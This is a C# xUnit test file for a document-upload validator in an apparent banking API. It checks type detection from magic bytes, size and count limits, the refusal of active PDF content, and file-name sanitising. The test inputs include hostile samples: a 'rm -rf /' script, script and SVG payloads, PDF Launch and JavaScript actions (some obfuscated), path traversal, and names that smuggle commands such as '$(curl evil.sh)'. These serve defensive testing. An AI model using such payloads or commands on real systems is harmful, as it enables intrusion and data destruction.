using System.Text;
using Microsoft.AspNetCore.Http;
using NeoBanking.Api.Documents;
using Xunit;

namespace NeoBanking.Api.Tests;

public sealed class UploadGateTests
{
    private static readonly CancellationToken Ct = CancellationToken.None;
    private static readonly byte[] Jpeg = [0xff, 0xd8, 0xff, 0xe0, 1, 2, 3];
    private static readonly byte[] Png = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2];
    private static byte[] Pdf(string body = "1 0 obj << /Type /Catalog >> endobj") => Encoding.Latin1.GetBytes("%PDF-1.7\n" + body);

    private static IFormFile File(byte[] bytes, string name, string declaredType) =>
        new FormFile(new MemoryStream(bytes), 0, bytes.Length, "file", name)
        {
            Headers = new HeaderDictionary(), ContentType = declaredType
        };

    [Fact]
    public async Task TypeComesFromTheBytesNotFromWhatTheCallerSays()
    {
        var (files, error) = await UploadGate.CheckAsync([
            File(Jpeg, "photo.pdf", "application/pdf"),
            File(Png, "scan", "application/x-msdownload"),
            null,
            File(Pdf(), "statement.PDF", "text/html")
        ], Ct);

        Assert.Null(error);
        Assert.Equal(["image/jpeg", "image/png", "application/pdf"], files.Select(x => x.ContentType));
        Assert.Equal(["photo.jpg", "scan.png", "statement.pdf"], files.Select(x => x.FileName));
        Assert.Equal("image/jpeg", files[0].ToContent().Headers.ContentType!.MediaType);
        Assert.Equal(Jpeg, files[0].Bytes);
    }

    [Theory]
    [InlineData("MZ\u0090\u0000 this program cannot be run in DOS mode", "invoice.pdf", "application/pdf")]
    [InlineData("<html><script>alert(1)</script></html>", "id.jpg", "image/jpeg")]
    [InlineData("<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"x()\"/>", "logo.png", "image/png")]
    [InlineData("PK\u0003\u0004 word/vbaProject.bin", "letter.pdf", "application/pdf")]
    [InlineData("#!/bin/sh\nrm -rf /", "proof.png", "image/png")]
    public async Task AnythingThatIsNotReallyAPdfJpegOrPngIsRefusedWhateverItIsCalled(string content, string name, string declaredType)
    {
        var (files, error) = await UploadGate.CheckAsync([File(Encoding.Latin1.GetBytes(content), name, declaredType)], Ct);
        Assert.Empty(files);
        Assert.Equal("upload.type", error!.Code);
        Assert.Equal(400, error.StatusCode);
    }

    [Fact]
    public async Task EmptyOversizedAndTooManyFilesAreRefused()
    {
        Assert.Equal("upload.empty", (await UploadGate.CheckAsync([File([], "a.pdf", "application/pdf")], Ct)).Error!.Code);

        var big = new byte[UploadGate.MaxBytes + 1];
        Jpeg.CopyTo(big, 0);
        var oversized = await UploadGate.CheckAsync([File(big, "a.jpg", "image/jpeg")], Ct);
        Assert.Equal("upload.size", oversized.Error!.Code);
        Assert.Equal(413, oversized.Error.StatusCode);

        var many = Enumerable.Range(0, UploadGate.MaxFiles + 1).Select(_ => File(Jpeg, "a.jpg", "image/jpeg"));
        Assert.Equal("upload.count", (await UploadGate.CheckAsync(many, Ct)).Error!.Code);

        // One bad file refuses the whole upload: nothing is passed on.
        var mixed = await UploadGate.CheckAsync([File(Jpeg, "a.jpg", "image/jpeg"), File("MZ"u8.ToArray(), "b.jpg", "image/jpeg")], Ct);
        Assert.Empty(mixed.Files);
        Assert.NotNull(mixed.Error);
    }

    [Theory]
    [InlineData("<< /S /JavaScript /JS (app.alert(1)) >>")]
    [InlineData("<< /OpenAction << /S /Launch /F (cmd.exe) >> >>")]
    [InlineData("<< /Names << /EmbeddedFiles 5 0 R >> >>")]
    [InlineData("<< /Type /Filespec /EF << /F 7 0 R >> /Type /EmbeddedFile >>")]
    [InlineData("<< /S /J#61vaScript /J#53(x) >>")]
    [InlineData("<</JS<6170702e616c657274283129>>>")]
    public async Task PdfsThatCanRunOrCarrySomethingAreRefused(string body)
    {
        var (files, error) = await UploadGate.CheckAsync([File(Pdf(body), "statement.pdf", "application/pdf")], Ct);
        Assert.Empty(files);
        Assert.Equal("upload.active_content", error!.Code);
    }

    [Theory]
    [InlineData("<< /Type /Page /Contents 4 0 R >> (invoice for JS Consulting, see /JSON export)")]
    [InlineData("<< /Subtype /JSONData /Launcher 1 /EmbeddedFileSpecNote 2 >>")]
    [InlineData("<< /OpenAction [3 0 R /Fit] >>")]
    public async Task OrdinaryPdfsPass(string body)
    {
        var (files, error) = await UploadGate.CheckAsync([File(Pdf(body), "statement.pdf", "application/pdf")], Ct);
        Assert.Null(error);
        Assert.Single(files);
    }

    [Theory]
    [InlineData("../../etc/passwd", "application/pdf", "passwd.pdf")]
    [InlineData("C:\\Users\\x\\résumé (final).docm", "application/pdf", "résumé final.pdf")]
    [InlineData("invoice.pdf.exe", "image/png", "invoicepdf.png")]
    [InlineData("\"; rm -rf / #.jpg", "image/jpeg", "document.jpg")]
    [InlineData("pay $(curl evil.sh) now; ok.jpg", "image/jpeg", "pay curl evilsh now ok.jpg")]
    [InlineData("<script>.png", "image/png", "script.png")]
    [InlineData("", "image/jpeg", "document.jpg")]
    [InlineData(null, "application/pdf", "document.pdf")]
    public void NamesArePassedOnWithoutPathsMarkupOrAMisleadingExtension(string? original, string type, string expected) =>
        Assert.Equal(expected, UploadGate.SafeName(original, type));

    [Fact]
    public void LongNamesAreCut() =>
        Assert.Equal(new string('a', 100) + ".pdf", UploadGate.SafeName(new string('a', 500) + ".pdf", "application/pdf"));

    [Fact]
    public void Base64ImagesMustReallyBeImages()
    {
        Assert.Null(UploadGate.CheckBase64Image(Convert.ToBase64String(Jpeg)));
        Assert.Null(UploadGate.CheckBase64Image("data:image/png;base64," + Convert.ToBase64String(Png)));
        Assert.Equal("upload.type", UploadGate.CheckBase64Image(Convert.ToBase64String(Pdf()))!.Code);
        Assert.Equal("upload.type", UploadGate.CheckBase64Image("data:image/png;base64," + Convert.ToBase64String("MZ\0\0"u8))!.Code);
        Assert.Equal("upload.type", UploadGate.CheckBase64Image("https://attacker.example/x.png")!.Code);
        Assert.Equal("upload.type", UploadGate.CheckBase64Image("data:image/png,rawtext")!.Code);
        Assert.Equal("upload.size", UploadGate.CheckBase64Image(new string('A', UploadGate.MaxBytes * 2))!.Code);
    }
}
